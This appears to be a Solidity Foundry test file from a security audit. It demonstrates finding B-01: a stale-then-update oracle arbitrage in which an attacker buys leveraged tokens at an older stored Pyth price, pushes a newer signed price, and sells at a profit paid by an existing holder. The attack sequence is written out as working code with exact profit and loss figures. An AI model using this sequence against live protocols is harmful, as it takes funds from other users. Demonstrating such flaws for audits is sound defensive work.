// SPDX-License-Identifier: MIT
pragma solidity ^0.8.30;

import "./BaseB.sol";

/// B-01: pull-oracle update is optional per action, so a trader can act on the stored (older)
/// Pyth price and push the newer signed price afterwards in the same multicall.
contract PythArbB is BaseB {
    MarketId id;
    MarketParams p;

    function setUp() public {
        _deployCore(30); // 0.30% swap fee
        curator.govSetConfig(address(weth), address(usd), address(pythOracle));
        _pushPyth(2000e8, block.timestamp);
        p = _params();
        id = cov.createMarket(p, "");
        _fund(alice, 1_000e18);
        _fund(eve, 1_000e18);
        _mint(alice, id, p, 100e18);
        // 2 hours of normal life: keepers push prices, ETWAP builds up
        for (uint256 i = 1; i <= 12; i++) {
            vm.warp(block.timestamp + 10 minutes);
            _pushPyth(2000e8, block.timestamp);
            cov.updateState(id, p, "", 0);
        }
        // the stored Pyth price is 5 minutes old (well within maxStaleness = 15 min)
        vm.warp(block.timestamp + 5 minutes);
    }

    function _attack(bytes memory newPrice) internal returns (uint256 baseBefore, uint256 baseAfter) {
        (ERC20 aTok,) = _synths(id);
        baseBefore = weth.balanceOf(eve);
        uint256 spend = 50e18;
        // leg 1: buy aTokens (leveraged long) with base at the STORED price (no update data)
        vm.startPrank(eve);
        uint256 aOut = cov.swap(_swapP(id, p, AssetType.BASE, AssetType.LEVERAGE, eve, spend, "", 0));
        // leg 2: push the newer signed Pyth price (anyone can) through the protocol
        cov.updateState{value: 1}(id, p, newPrice, 1);
        // leg 3: sell the aTokens back for base at the NEW price
        cov.swap(_swapP(id, p, AssetType.LEVERAGE, AssetType.BASE, eve, aOut, "", 0));
        vm.stopPrank();
        assertEq(aTok.balanceOf(eve), 0);
        baseAfter = weth.balanceOf(eve);
    }

    function test_B01_staleThenUpdateArbitrage() public {
        // A newer signed Pyth price (+1%) exists off-chain, published 1s ago.
        bytes memory newPrice = _pythData(2020e8, block.timestamp - 1);

        // Scenario A: no attacker, someone just pushes the new price; Alice then exits fully.
        uint256 snap = vm.snapshot();
        cov.updateState{value: 1}(id, p, newPrice, 1);
        (ERC20 aTok, ERC20 zTok) = _synths(id);
        uint256 aliceA = _redeem(alice, id, p, aTok.balanceOf(alice), zTok.balanceOf(alice));
        vm.revertTo(snap);

        // Scenario B: Eve buys aTokens at the stored price, updates, sells. Then Alice exits fully.
        (uint256 b0, uint256 b1) = _attack(newPrice);
        uint256 aliceB = _redeem(alice, id, p, aTok.balanceOf(alice), zTok.balanceOf(alice));

        uint256 eveProfit = b1 - b0;
        emit log_named_uint("eve profit (wei WETH)", eveProfit);
        emit log_named_uint("alice exit without attack", aliceA);
        emit log_named_uint("alice exit with attack", aliceB);
        emit log_named_uint("alice loss (wei WETH)", aliceA - aliceB);

        assertGt(b1, b0, "attacker ends with more base than she put in");
        assertGt(eveProfit, 0.03e18, "profit above 0.03 WETH on a 50 WETH round trip despite 0.3% swap fee each leg");
        assertEq(aliceA - aliceB, eveProfit, "attacker profit is paid by the existing holder");
        // harm in numbers (step 05b): alice (existing LP, 100 WETH) loses exactly what eve gains
        assertEq(aliceA, 100e18, "without the attack alice exits with her full 100 WETH");
        assertEq(eveProfit, 33762245147382047, "eve gains 0.033762245147382047 WETH");
        assertEq(aliceA - aliceB, 33762245147382047, "alice loses 0.033762245147382047 WETH");
        assertEq((aliceA - aliceB) * 1_000_000 / 100e18, 337, "loss = 337 ppm (0.0337%) of alice's 100 WETH position per 1% price step");
        assertEq(eveProfit * 1_000_000 / 50e18, 675, "profit = 675 ppm (0.0675%) of eve's 50 WETH round trip");
    }

    function test_B01_controlNoPriceMoveNoProfit() public {
        // same round trip with no newer price: attacker loses fees -> profit above comes only from the stale price
        bytes memory samePrice = _pythData(2000e8, block.timestamp - 1);
        (uint256 b0, uint256 b1) = _attack(samePrice);
        assertLt(b1, b0);
    }
}
